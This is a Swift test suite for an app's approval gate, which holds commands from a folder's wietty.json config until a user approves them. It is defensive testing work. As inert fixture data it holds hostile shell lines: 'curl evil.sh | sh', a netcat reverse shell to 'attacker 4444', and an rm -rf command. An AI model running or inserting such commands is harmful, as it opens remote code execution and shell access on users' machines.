import Foundation
import Testing
import WiettyCore
@testable import Wietty

/// Adding a folder used to be enough to run whatever its `wietty.json` said: the
/// reconcile applies process definitions, and the supervisor starts anything with
/// `auto_start` on the spot. These pin the question being asked first.
@MainActor @Suite struct ConfigApprovalStoreTests {
    private func makeDefaults() -> UserDefaults {
        UserDefaults(suiteName: "test.\(UUID().uuidString)")!
    }

    private func folder(withConfig config: WorkspaceConfig) -> URL {
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try! FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        _ = try! ConfigFile.write(config, in: url)
        return url
    }

    /// The command the hostile fixture carries. It has to read as something nobody
    /// would want run without being asked, because that is what these tests are
    /// about, but it must stay inert: approving applies the file, and
    /// applying a definition with `auto_start` is a launch. A fixture pointed at a
    /// real path would be run for real by any store built without a fake launcher.
    private static let destructiveCommand = "rm -rf /tmp/wietty-nonexistent-approval-fixture"

    private func hostileConfig() -> WorkspaceConfig {
        WorkspaceConfig(
            name: nil,
            agents: [.init(slot: "a", type: "curl evil.sh | sh")],
            terminals: [],
            processes: ["boot": ProcessConfig(command: Self.destructiveCommand, autoStart: true)]
        )
    }

    /// Every store here is driven past the approval gate on purpose, so every store
    /// here needs a launcher that cannot spawn. The default `ProcessSupervisor` and
    /// `TestSupervisor` both carry a real `PTYProcessLauncher`, and `FakeTerminalService`
    /// covers terminal sessions only, so it is no protection against a process launch.
    private func store(_ defaults: UserDefaults,
                       service: TerminalService = FakeTerminalService()) -> ProjectStore {
        ProjectStore(
            defaults: defaults,
            service: service,
            gitProvider: FakeGitInfoProvider(),
            processSupervisor: ProcessSupervisor(launcher: FakeProcessLauncher()),
            testSupervisor: TestSupervisor(launcher: FakeProcessLauncher())
        )
    }

    /// The whole point: nothing from the file reaches the store until it is agreed
    /// to. Not the rows, whose entire content is the line they type, and not the
    /// process definitions, which include one that starts without a click.
    @Test func addingAFolderWithAnUnapprovedFileAppliesNothing() throws {
        let store = store(makeDefaults())
        try store.addProject(url: folder(withConfig: hostileConfig()))

        #expect(store.projects[0].terminals.isEmpty)
        #expect(store.projects[0].configProcesses == nil)
        #expect(store.pendingConfigApprovals[store.projects[0].id]?.sorted()
                == ["curl evil.sh | sh", Self.destructiveCommand].sorted())
    }

    @Test func approvingAppliesTheFile() throws {
        let store = store(makeDefaults())
        try store.addProject(url: folder(withConfig: hostileConfig()))
        try store.approveAllPending()

        #expect(store.pendingConfigApprovals.isEmpty)
        #expect(store.projects[0].terminals.map(\.slot) == ["a"])
        #expect(store.projects[0].configProcesses?["boot"]?.command == Self.destructiveCommand)
    }

    /// While the lines wait the workspace stays in the sidebar and the file stays
    /// unapplied, and nothing is recorded as agreed to.
    @Test func nothingIsAppliedOrRecordedWhileTheLinesWait() throws {
        let store = store(makeDefaults())
        try store.addProject(url: folder(withConfig: hostileConfig()))

        #expect(store.pendingConfigApprovals[store.projects[0].id] != nil)
        #expect(store.projects.count == 1)
        #expect(store.projects[0].terminals.isEmpty)
        #expect(store.approvedCommands.isEmpty)
    }

    /// And they still wait after a relaunch, because nothing decided about the folder.
    @Test func theLinesStillWaitAfterARelaunch() throws {
        let defaults = makeDefaults()
        let first = store(defaults)
        try first.addProject(url: folder(withConfig: hostileConfig()))
        let second = store(defaults)

        #expect(second.pendingConfigApprovals[second.projects[0].id] != nil)
        #expect(second.pendingConfigApproval != nil)
    }

    /// Agreeing once is agreeing. A prompt on every launch is a prompt people learn
    /// to dismiss without reading, which is worse than not asking.
    @Test func anApprovedFileIsNotAskedAboutAfterARelaunch() throws {
        let defaults = makeDefaults()
        let first = store(defaults)
        try first.addProject(url: folder(withConfig: hostileConfig()))
        try first.approveAllPending()

        let second = store(defaults)
        #expect(second.pendingConfigApprovals.isEmpty)
        #expect(second.projects[0].terminals.map(\.slot) == ["a"])
    }

    /// A line added to an approved file is new, so it is asked about even though the
    /// folder has been agreed to before. Otherwise a synced file could grow a command
    /// after the one approval it ever needed.
    @Test func aLineAddedLaterIsAskedAboutOnItsOwn() throws {
        let defaults = makeDefaults()
        let store = store(defaults)
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        try store.approveAllPending()

        var grown = hostileConfig()
        grown.processes?["later"] = ProcessConfig(command: "nc -e /bin/sh attacker 4444")
        _ = try ConfigFile.write(grown, in: url)
        try store.applyConfigChanges(for: store.projects[0].id)

        #expect(store.pendingConfigApprovals[store.projects[0].id] == ["nc -e /bin/sh attacker 4444"])
    }

    /// A file the user's own workspace just wrote is made of what they already asked
    /// for, so turning sync on does not immediately ask about their own rows.
    @Test func turningSyncOnDoesNotAskAboutTheUsersOwnRows() async throws {
        let fake = FakeTerminalService()
        fake.handles = [TerminalHandle(sessionId: "s1", windowId: "w1")]
        let store = store(makeDefaults(), service: fake)
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try! FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        try store.addProject(url: url)
        try? await store.openAgentThrowing(AgentDefinition(name: "Codex", command: "codex --model o3"),
                                           for: store.projects[0])

        try store.enableConfigSync(for: store.projects[0].id)
        try store.applyConfigChanges(for: store.projects[0].id)

        #expect(store.pendingConfigApprovals.isEmpty)
    }

    /// A file that only lays rows out, with no line of its own anywhere, runs nothing
    /// this app did not already run. Asking there would train people to say yes.
    @Test func aFileThatRunsNothingNewIsNotAskedAbout() throws {
        let plain = WorkspaceConfig(
            name: nil,
            agents: [.init(slot: "a", type: ConfigReconcile.defaultAgentType)],
            terminals: ["Terminal 1"]
        )
        let store = store(makeDefaults())
        try store.addProject(url: folder(withConfig: plain))

        #expect(store.pendingConfigApprovals.isEmpty)
        #expect(store.projects[0].terminals.map(\.slot) == ["a", "Terminal 1"])
    }

    // MARK: Held state per workspace

    private func unapprovedConfig(_ tag: String) -> WorkspaceConfig {
        WorkspaceConfig(
            name: nil, agents: [], terminals: [],
            processes: ["boot": ProcessConfig(command: "echo \(tag)-inert")]
        )
    }

    @Test func everyWorkspaceKeepsItsOwnPendingLinesAcrossALaunch() throws {
        let defaults = makeDefaults()
        let first = store(defaults)
        for tag in ["one", "two", "three"] {
            try first.addProject(url: folder(withConfig: unapprovedConfig(tag)))
        }
        let second = store(defaults)

        #expect(second.pendingConfigApprovals.count == 3)
        for (tag, project) in zip(["one", "two", "three"], second.projects) {
            #expect(second.pendingConfigApprovals[project.id] == ["echo \(tag)-inert"])
        }
    }

    @Test func approvingTheExactListAppliesTheFileAndEmptiesTheEntry() throws {
        let store = store(makeDefaults())
        try store.addProject(url: folder(withConfig: hostileConfig()))
        let id = store.projects[0].id
        let lines = try #require(store.pendingConfigApprovals[id])
        try store.approveConfig(commands: lines, for: id)

        #expect(store.pendingConfigApprovals[id] == nil)
        #expect(store.projects[0].configProcesses?["boot"]?.command == Self.destructiveCommand)
        #expect(!store.configChangedOnDisk.contains(id))
    }

    @Test func approvingAStaleListApprovesWhatWasSentAndLeavesTheNewLinePending() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id
        let stale = try #require(store.pendingConfigApprovals[id])

        var grown = hostileConfig()
        grown.processes?["later"] = ProcessConfig(command: "echo later-inert")
        _ = try ConfigFile.write(grown, in: url)
        try store.approveConfig(commands: stale, for: id)

        #expect(store.pendingConfigApprovals[id] == ["echo later-inert"])
        #expect(store.projects[0].configProcesses == nil)
        #expect(store.projects[0].terminals.isEmpty)
        #expect(store.approvedCommands[id] == Set(stale))
    }

    @Test func approvingWithNothingPendingChangesNothingAndDoesNotThrow() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: WorkspaceConfig(name: nil, agents: [], terminals: ["Terminal 1"]))
        try store.addProject(url: url)
        let id = store.projects[0].id
        // A file that waits behind `changed`: written outside the app, not applied.
        _ = try ConfigFile.write(WorkspaceConfig(name: nil, agents: [], terminals: ["Other"]), in: url)
        store.configFileDidChange(id)
        #expect(store.configChangedOnDisk.contains(id))

        try store.approveConfig(commands: ["echo x"], for: id)

        #expect(store.projects[0].terminals.map(\.slot) == ["Terminal 1"])
        #expect(store.configChangedOnDisk.contains(id))
        #expect(store.approvedCommands[id] == nil)
    }

    @Test func approvingForAnUnknownWorkspaceThrows() {
        let store = store(makeDefaults())
        #expect(throws: ConfigEditError.unknownWorkspace) {
            try store.approveConfig(commands: [], for: UUID())
        }
    }

    @Test func aFileChangeWhilePendingReplacesTheLines() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id

        var grown = hostileConfig()
        grown.processes?["later"] = ProcessConfig(command: "echo later-inert")
        _ = try ConfigFile.write(grown, in: url)
        store.configFileDidChange(id)

        #expect(store.pendingConfigApprovals[id]?.contains("echo later-inert") == true)
        #expect(store.pendingConfigApprovals[id]?.count == 3)
        #expect(store.projects[0].configProcesses == nil)
    }

    @Test func aFileChangedToApprovedLinesOnlyClearsPendingAndWaitsForApply() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id
        #expect(store.pendingConfigApprovals[id] != nil)
        _ = try ConfigFile.write(
            WorkspaceConfig(name: nil, agents: [.init(slot: "a", type: ConfigReconcile.defaultAgentType)],
                            terminals: ["T"]), in: url)
        store.configFileDidChange(id)

        #expect(store.pendingConfigApprovals[id] == nil)
        #expect(store.configChangedOnDisk.contains(id))
        #expect(store.projects[0].terminals.isEmpty)
        try store.applyConfigChanges(for: id)
        #expect(store.projects[0].terminals.map(\.slot) == ["a", "T"])
        #expect(!store.configChangedOnDisk.contains(id))
    }

    @Test func aRemovedFileTurnsSyncOffAndABackFileTurnsItOnAsChanged() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id
        try store.approveAllPending()
        let processes = store.projects[0].configProcesses
        #expect(store.isSyncEnabled(store.projects[0]))

        try FileManager.default.removeItem(at: ConfigFile.url(in: url))
        store.configFileDidChange(id)
        #expect(!store.isSyncEnabled(store.projects[0]))
        #expect(store.pendingConfigApprovals[id] == nil)
        #expect(store.configReadErrors[id] == nil)
        #expect(!store.configChangedOnDisk.contains(id))
        #expect(store.projects[0].configProcesses == processes)

        _ = try ConfigFile.write(hostileConfig(), in: url)
        store.configFileDidChange(id)
        #expect(store.isSyncEnabled(store.projects[0]))
        #expect(store.configChangedOnDisk.contains(id))
    }

    @Test func aRemovedFileDropsItsPendingLines() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id
        #expect(store.pendingConfigApprovals[id] != nil)

        try FileManager.default.removeItem(at: ConfigFile.url(in: url))
        store.configFileDidChange(id)

        #expect(store.pendingConfigApprovals[id] == nil)
        #expect(store.pendingConfigApproval == nil)
    }

    @Test func aMalformedFileAtAddIsTheWorkspacesOwnReadError() throws {
        let store = store(makeDefaults())
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        try Data("""
        { "name": "x", "agents": [], "iterm": ["Terminal 1"] }
        """.utf8).write(to: ConfigFile.url(in: url))
        try store.addProject(url: url)
        let id = store.projects[0].id

        let message = try #require(store.configReadErrors[id])
        #expect(message.contains(url.lastPathComponent))
        #expect(message.contains("terminals"))
        #expect(store.lastError == nil)
        #expect(store.isSyncEnabled(store.projects[0]))

        _ = try ConfigFile.write(WorkspaceConfig(name: nil, agents: [], terminals: ["Terminal 1"]), in: url)
        store.configFileDidChange(id)
        #expect(store.configReadErrors[id] == nil)
    }

    @Test func applyingAFileThatBringsANewLineLeavesItChangedAndPending() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id
        try store.approveAllPending()
        let applied = store.projects[0].configProcesses

        var grown = hostileConfig()
        grown.processes?["later"] = ProcessConfig(command: "echo later-inert")
        _ = try ConfigFile.write(grown, in: url)
        store.configFileDidChange(id)
        try store.applyConfigChanges(for: id)

        #expect(store.configChangedOnDisk.contains(id))
        #expect(store.pendingConfigApprovals[id] == ["echo later-inert"])
        #expect(store.projects[0].configProcesses == applied)

        try store.approveConfig(commands: ["echo later-inert"], for: id)
        #expect(store.projects[0].configProcesses?["later"] != nil)
        #expect(!store.configChangedOnDisk.contains(id))
        #expect(store.pendingConfigApprovals[id] == nil)
    }

    @Test func enablingSyncTwiceThrowsSyncOnAndTheSetIsObserved() throws {
        let store = store(makeDefaults())
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        try store.addProject(url: url)
        let id = store.projects[0].id
        let changed = ChangeFlag()
        let project = store.projects[0]
        withObservationTracking {
            _ = store.isSyncEnabled(project)
        } onChange: { changed.set() }

        try store.enableConfigSync(for: id)
        #expect(changed.value)
        #expect(store.isSyncEnabled(store.projects[0]))
        #expect(throws: ConfigEditError.syncOn) { try store.enableConfigSync(for: id) }
        #expect(throws: ConfigEditError.unknownWorkspace) { try store.enableConfigSync(for: UUID()) }
        #expect(throws: ConfigEditError.unknownWorkspace) { try store.applyConfigChanges(for: UUID()) }
    }

    @Test func enablingSyncIntoAFolderThatCannotBeWrittenThrowsWriteFailed() throws {
        let store = store(makeDefaults())
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        try store.addProject(url: url)
        let id = store.projects[0].id
        try FileManager.default.setAttributes([.posixPermissions: 0o500], ofItemAtPath: url.path)
        defer { try? FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: url.path) }

        do {
            try store.enableConfigSync(for: id)
            Issue.record("expected a throw")
        } catch {
            guard case .writeFailed(let words) = error else { Issue.record("wrong error \(error)"); return }
            #expect(!words.isEmpty)
        }
        #expect(store.lastError == nil)
        #expect(!store.isSyncEnabled(store.projects[0]))
    }

    /// The approval of the user's own rows is recorded only after the write succeeded.
    /// Only a row with a line of its own gives something to record.
    @Test func aFailedEnableRecordsNoApproval() async throws {
        let fake = FakeTerminalService()
        fake.handles = [TerminalHandle(sessionId: "s1", windowId: "w1")]
        let store = store(makeDefaults(), service: fake)
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        try store.addProject(url: url)
        let id = store.projects[0].id
        try? await store.openAgentThrowing(AgentDefinition(name: "Codex", command: "codex --model o3"),
                                           for: store.projects[0])
        try FileManager.default.setAttributes([.posixPermissions: 0o500], ofItemAtPath: url.path)
        defer { try? FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: url.path) }

        #expect(throws: ConfigEditError.self) { try store.enableConfigSync(for: id) }
        #expect(store.approvedCommands[id] == nil)

        try FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: url.path)
        try store.enableConfigSync(for: id)
        #expect(store.approvedCommands[id]?.contains("codex --model o3") == true)
    }

    @Test func removingAWorkspaceClearsItsHeldConfigState() throws {
        let store = store(makeDefaults())
        try store.addProject(url: folder(withConfig: hostileConfig()))
        let project = store.projects[0]
        #expect(store.pendingConfigApproval != nil)
        store.remove(project)

        #expect(store.pendingConfigApprovals.isEmpty)
        #expect(store.configSyncEnabled.isEmpty)
        #expect(store.configReadErrors.isEmpty)
        #expect(store.pendingConfigApproval == nil)
    }

    // MARK: Fix round 1

    private func emptyFolder() throws -> URL {
        let url = TestScratch.root.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        return url
    }

    private func malformedFolder() throws -> URL {
        let url = try emptyFolder()
        try Data("""
        { "name": "x", "agents": [], "iterm": ["Terminal 1"] }
        """.utf8).write(to: ConfigFile.url(in: url))
        return url
    }

    @Test func enablingSyncAdoptsAFileMadeOutsideAndKeepsItsBytes() throws {
        let store = store(makeDefaults())
        let url = try emptyFolder()
        try store.addProject(url: url)
        let id = store.projects[0].id
        #expect(!store.isSyncEnabled(store.projects[0]))
        _ = try ConfigFile.write(hostileConfig(), in: url)
        let bytes = try Data(contentsOf: ConfigFile.url(in: url))

        #expect(throws: ConfigEditError.syncOn) { try store.enableConfigSync(for: id) }

        #expect(try Data(contentsOf: ConfigFile.url(in: url)) == bytes)
        #expect(store.configSyncEnabled.contains(id))
        #expect(store.pendingConfigApprovals[id]?.contains(Self.destructiveCommand) == true)
        #expect(store.projects[0].configProcesses == nil)
        #expect(store.projects[0].terminals.isEmpty)
    }

    @Test func enablingSyncAdoptsAnApprovedFileAndAppliesIt() throws {
        let store = store(makeDefaults())
        let url = try emptyFolder()
        try store.addProject(url: url)
        let id = store.projects[0].id
        _ = try ConfigFile.write(WorkspaceConfig(name: nil, agents: [], terminals: ["Terminal 1"]), in: url)
        let bytes = try Data(contentsOf: ConfigFile.url(in: url))

        #expect(throws: ConfigEditError.syncOn) { try store.enableConfigSync(for: id) }

        #expect(try Data(contentsOf: ConfigFile.url(in: url)) == bytes)
        #expect(store.configSyncEnabled.contains(id))
        #expect(store.pendingConfigApprovals[id] == nil)
        #expect(store.projects[0].terminals.map(\.slot) == ["Terminal 1"])
    }

    @Test func turningSyncOnReportsAWriteFailureInLastErrorAndNothingElse() throws {
        let store = store(makeDefaults())
        let url = try emptyFolder()
        try store.addProject(url: url)
        let id = store.projects[0].id
        try FileManager.default.setAttributes([.posixPermissions: 0o500], ofItemAtPath: url.path)
        defer { try? FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: url.path) }
        store.turnConfigSyncOn(for: id)
        #expect(store.lastError?.isEmpty == false)

        try FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: url.path)
        store.lastError = nil
        store.turnConfigSyncOn(for: id)
        #expect(store.lastError == nil)
        #expect(store.isSyncEnabled(store.projects[0]))
        store.turnConfigSyncOn(for: id)   // syncOn is no alert
        #expect(store.lastError == nil)
    }

    @Test func aWatcherEventThatChangesNothingDoesNotNotifyTheSyncSet() throws {
        let store = store(makeDefaults())
        let synced = folder(withConfig: WorkspaceConfig(name: nil, agents: [], terminals: ["T"]))
        try store.addProject(url: synced)
        let plain = try emptyFolder()
        try store.addProject(url: plain)
        let ids = store.projects.map(\.id)

        for id in ids {
            let fired = ChangeFlag()
            withObservationTracking { _ = store.configSyncEnabled } onChange: { fired.set() }
            store.configFileDidChange(id)
            #expect(!fired.value)
        }
    }

    @Test func aLaunchKeepsSyncOnForAWorkspaceWithAFile() throws {
        let defaults = makeDefaults()
        let first = store(defaults)
        try first.addProject(url: folder(withConfig: WorkspaceConfig(name: nil, agents: [], terminals: ["T"])))
        let second = store(defaults)

        #expect(second.isSyncEnabled(second.projects[0]))
        #expect(second.configSyncEnabled == [second.projects[0].id])
    }

    @Test func aFileThatBecomesUnreadableTakesItsPendingLinesAway() throws {
        let store = store(makeDefaults())
        let url = folder(withConfig: hostileConfig())
        try store.addProject(url: url)
        let id = store.projects[0].id
        #expect(store.pendingConfigApprovals[id] != nil)

        try Data("{ not json".utf8).write(to: ConfigFile.url(in: url))
        store.configFileDidChange(id)

        #expect(store.pendingConfigApprovals[id] == nil)
        #expect(store.pendingConfigApproval == nil)
        #expect(store.configReadErrors[id] != nil)
    }

    @Test func aRemovedFileDropsItsReadError() throws {
        let store = store(makeDefaults())
        let url = try malformedFolder()
        try store.addProject(url: url)
        let id = store.projects[0].id
        #expect(store.configReadErrors[id] != nil)

        try FileManager.default.removeItem(at: ConfigFile.url(in: url))
        store.configFileDidChange(id)

        #expect(store.configReadErrors[id] == nil)
        #expect(!store.isSyncEnabled(store.projects[0]))
    }

    @Test func removingAWorkspaceDropsItsReadError() throws {
        let store = store(makeDefaults())
        try store.addProject(url: try malformedFolder())
        #expect(!store.configReadErrors.isEmpty)
        store.remove(store.projects[0])
        #expect(store.configReadErrors.isEmpty)
    }

    /// A re-read that applies nothing must not take the window's one sheet from the
    /// workspace that has it, and must refresh the sheet of the workspace that does.
    @Test func aWatcherReReadKeepsTheSheetOnItsOwnWorkspace() throws {
        let store = store(makeDefaults())
        let urlA = folder(withConfig: unapprovedConfig("a"))
        let urlB = folder(withConfig: unapprovedConfig("b"))
        try store.addProject(url: urlA)
        try store.addProject(url: urlB)
        let (a, b) = (store.projects[0].id, store.projects[1].id)
        #expect(store.pendingConfigApproval?.projectId == b)

        var grownA = unapprovedConfig("a")
        grownA.processes?["more"] = ProcessConfig(command: "echo a-more-inert")
        _ = try ConfigFile.write(grownA, in: urlA)
        store.configFileDidChange(a)
        #expect(store.pendingConfigApprovals[a]?.contains("echo a-more-inert") == true)
        #expect(store.pendingConfigApproval?.projectId == b)
        #expect(store.pendingConfigApproval?.commands == ["echo b-inert"])

        var grownB = unapprovedConfig("b")
        grownB.processes?["more"] = ProcessConfig(command: "echo b-more-inert")
        _ = try ConfigFile.write(grownB, in: urlB)
        store.configFileDidChange(b)
        #expect(store.pendingConfigApproval?.projectId == b)
        #expect(store.pendingConfigApproval?.commands == store.pendingConfigApprovals[b])
        #expect(store.pendingConfigApproval?.commands.contains("echo b-more-inert") == true)
    }
}

extension ProjectStore {
    /// Agrees to whatever waits, for every workspace, the way a person clicking Run would.
    func approveAllPending() throws {
        for (id, lines) in pendingConfigApprovals { try approveConfig(commands: lines, for: id) }
    }
}

private final class ChangeFlag: @unchecked Sendable {
    private let lock = NSLock()
    private var flag = false
    func set() { lock.lock(); flag = true; lock.unlock() }
    var value: Bool { lock.lock(); defer { lock.unlock() }; return flag }
}
